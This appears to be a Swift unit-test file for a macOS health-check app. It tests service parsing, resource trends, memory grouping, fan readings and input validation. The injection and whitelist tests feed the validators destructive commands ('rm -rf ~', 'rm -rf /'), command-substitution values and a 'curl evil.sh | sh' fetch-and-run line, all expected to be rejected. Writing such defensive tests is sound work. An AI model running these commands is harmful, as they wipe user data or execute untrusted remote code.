import XCTest
@testable import HealthCheck

final class StartupControlTests: XCTestCase {
    func testParsesDisabledServicesInBothFormats() {
        let out = """
        \tdisabled services = {
        \t\t"com.docker.helper" => enabled
        \t\t"com.adobe.GC.AGM" => disabled
        \t\t"org.old.style" => true
        \t\t"org.old.on" => false
        \t}
        """
        XCTAssertEqual(StartupControl.parseDisabled(out), ["com.adobe.GC.AGM", "org.old.style"])
        XCTAssertTrue(StartupControl.parseDisabled("").isEmpty)
    }

    func testRejectsLabelsThatCouldInjectShell() {
        XCTAssertTrue(StartupControl.safe("com.google.keystone.agent"))
        XCTAssertTrue(StartupControl.safe("/Library/LaunchDaemons/com.x.plist", path: true))
        for bad in ["com.x; rm -rf ~", "a'b", "$(whoami)", "-flag", "a`b`", "", "x\ny"] {
            XCTAssertFalse(StartupControl.safe(bad), bad)
        }
        XCTAssertFalse(StartupControl.safe("/tmp/a'; rm -rf /'", path: true))
    }

    func testCautionCoversBankVpnAndUpdaters() {
        func item(_ label: String) -> StartupItem {
            StartupItem(path: "/x/\(label).plist", label: label, program: "/x", scope: .user, runsAtLoad: true,
                        keepsAlive: false, problem: nil, running: true)
        }
        XCTAssertNotNil(StartupControl.caution(for: item("com.topazofd.warsaw.agent")))
        XCTAssertNotNil(StartupControl.caution(for: item("io.tailscale.ipn.macsys")))
        XCTAssertNotNil(StartupControl.caution(for: item("com.google.keystone.agent")))
        XCTAssertNil(StartupControl.caution(for: item("com.spotify.webhelper")))
    }
}

final class TriFactsTests: XCTestCase {
    func testMostSeriousVerdictComesFirstAndIsNumbered() {
        let ranked = TriFacts.prioritized([
            "MEMÓRIA: OK. Não é a causa de lentidão.",
            "CPU: Chrome está pesado há um tempo.",
            "DISCO: QUASE CHEIO (11 GB livres).",
        ])
        XCTAssertEqual(ranked.count, 3)
        XCTAssertTrue(ranked[0].hasPrefix("1. DISCO"))
        XCTAssertTrue(ranked[1].hasPrefix("2. CPU"))
        XCTAssertTrue(ranked[2].hasPrefix("3. MEMÓRIA"))
    }

    func testDurationToMinutes() {
        XCTAssertEqual(TriFacts.minutes("01:23:45"), 83)
        XCTAssertEqual(TriFacts.minutes("00:31"), 0)
        XCTAssertEqual(TriFacts.minutes("45:10"), 45)
        XCTAssertEqual(TriFacts.minutes("lixo"), 0)
    }

    func testTrendsReportSwapGrowthHeatAndDisk() {
        let now = Date()
        var points: [MinutePoint] = []
        for i in 0..<60 {
            let x = Double(i)
            let date: Date = now.addingTimeInterval((x - 59.5) * 60)
            let cpu: Double = i < 30 ? 90 : 10
            let temp: Double = i < 8 ? 97 : 60
            points.append(MinutePoint(date: date, cpu: cpu, memory: 70, swapGB: 1 + x * 0.05, diskFreeGB: 20 - x * 0.1, temperature: temp))
        }
        let lines = TriFacts.trends(points, now: now)
        XCTAssertEqual(lines.count, 1, "sem dados além de 1 h, não repete a linha de 6 h: \(lines)")
        let line = lines[0]
        XCTAssertTrue(line.contains("30 min acima de 70%"), line)
        XCTAssertTrue(line.contains("pico de temperatura 97 °C"), line)
        XCTAssertTrue(line.contains("8 min acima de 95 °C"), line)
        XCTAssertTrue(line.contains("swap +3,0 GB"), line)
        XCTAssertTrue(line.hasPrefix("Última hora"), line)
        XCTAssertTrue(line.contains("espaço livre -6 GB"), line)
    }

    func testSixHourLineAppearsWhenThereIsOlderData() {
        let now = Date()
        var points: [MinutePoint] = []
        for i in 0..<300 {
            let date: Date = now.addingTimeInterval(Double(i - 300) * 60)
            points.append(MinutePoint(date: date, cpu: 20, memory: 60, swapGB: 1, diskFreeGB: 30))
        }
        let lines = TriFacts.trends(points, now: now)
        XCTAssertEqual(lines.count, 2, "\(lines)")
        XCTAssertTrue(lines[1].hasPrefix("Últimas 6 h"))
    }

    func testTrendsWithShortHistorySayItIsShort() {
        XCTAssertTrue(TriFacts.trends([], now: Date())[0].contains("Histórico ainda curto"))
    }
}

final class MemoryGroupingTests: XCTestCase {
    private func proc(_ name: String, _ path: String) -> ProcInfo {
        ProcInfo(pid: 1, ppid: 1, name: name, path: path, user: "k", uid: 501, cpu: 0, memory: 1, threads: 1,
                 bundleID: nil, isApp: false, started: nil, hasIntervalCPU: false)
    }

    func testHelpersCountAsTheirApp() {
        XCTAssertEqual(MemoryExplainer.appName(proc("Browser Helper (Renderer)",
            "/Applications/Arc.app/Contents/Frameworks/ArcCore.framework/Helpers/Browser Helper (Renderer).app/Contents/MacOS/Browser Helper (Renderer)")), "Arc")
        XCTAssertEqual(MemoryExplainer.appName(proc("Google Chrome Helper", "/Applications/Google Chrome.app/Contents/Frameworks/x")), "Google Chrome")
        XCTAssertEqual(MemoryExplainer.appName(proc("com.docker.backend", "/Applications/Docker.app/Contents/MacOS/com.docker.backend")), "Docker")
    }

    func testDoesNotMistakeComAppleForAnApp() {
        let vm = proc("Serviço de Máquina Virtual do app Docker",
                      "/System/Library/Frameworks/Virtualization.framework/Versions/A/XPCServices/com.apple.Virtualization.VirtualMachine.xpc/Contents/MacOS/com.apple.Virtualization.VirtualMachine")
        XCTAssertEqual(MemoryExplainer.appName(vm), "Docker")
        XCTAssertEqual(MemoryExplainer.appName(proc("mds_stores", "/System/Library/Frameworks/CoreServices.framework/x/mds_stores")), "mds_stores")
    }
}

final class HistoryAndSensorTests: XCTestCase {
    func testOldHistoryFilesWithoutTemperatureStillLoad() throws {
        let json = #"[{"date":0,"cpu":10,"memory":50,"swapGB":1,"diskFreeGB":20}]"#
        let points = try JSONDecoder().decode([MinutePoint].self, from: Data(json.utf8))
        XCTAssertEqual(points.count, 1)
        XCTAssertNil(points[0].temperature)
    }

    func testHottestPicksTheHighestGroup() {
        var r = CPUTemperatureReading(performance: .init([70, 81]), efficiency: .init([60]), sampledAt: 0)
        XCTAssertEqual(r.hottest, 81)
        r.gpu = .init([95])
        XCTAssertEqual(r.hottest, 81, "hottest é só CPU; GPU aparece separada")
        let fan = CPUTemperatureReading.Fan(rpm: 3400, minimum: 2300, maximum: 6800)
        XCTAssertEqual(fan.fraction, 0.5, accuracy: 0.001)
    }
}

final class TriActionWhitelistTests: XCTestCase {
    func testOnlyKnownActionsPass() {
        XCTAssertNotNil(TriAction.parse("esvaziar_lixeira"))
        XCTAssertNotNil(TriAction.parse("ajustes: battery"))
        XCTAssertNil(TriAction.parse("rm -rf /"))
        XCTAssertNil(TriAction.parse("mostrar: /var/log/system.log"), "fora da pasta pessoal")
        XCTAssertNil(TriAction.parse("executar: curl evil.sh | sh"))
    }
}

final class FanEffortTests: XCTestCase {
    func testMinimumSpeedCountsAsIdle() {
        let atMin = CPUTemperatureReading.Fan(rpm: 2318, minimum: 2317, maximum: 6800)
        XCTAssertTrue(atMin.isIdle)
        XCTAssertEqual(atMin.effort, 0, accuracy: 0.01)
        let stopped = CPUTemperatureReading.Fan(rpm: 0, minimum: 2317, maximum: 6800)
        XCTAssertTrue(stopped.isIdle)
        let half = CPUTemperatureReading.Fan(rpm: 4558, minimum: 2317, maximum: 6800)
        XCTAssertEqual(half.effort, 0.5, accuracy: 0.01)
        XCTAssertFalse(half.isIdle)
    }
}

/// Catches "\\(x)" typed by mistake: it shows the code on screen instead of the value.
final class SourceHygieneTests: XCTestCase {
    func testNoEscapedInterpolationInSources() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
        var offenders: [String] = []
        for folder in ["Sources", "Widget"] {
            let dir = root.appendingPathComponent(folder)
            guard let files = FileManager.default.enumerator(at: dir, includingPropertiesForKeys: nil) else { continue }
            for case let url as URL in files where url.pathExtension == "swift" {
                let lines = try String(contentsOf: url, encoding: .utf8).components(separatedBy: "\n")
                for (n, line) in lines.enumerated() where line.contains("\\\\(") {
                    offenders.append("\(url.lastPathComponent):\(n + 1)")
                }
            }
        }
        XCTAssertEqual(offenders, [], "Texto com \\\\( aparece literal na tela")
    }
}
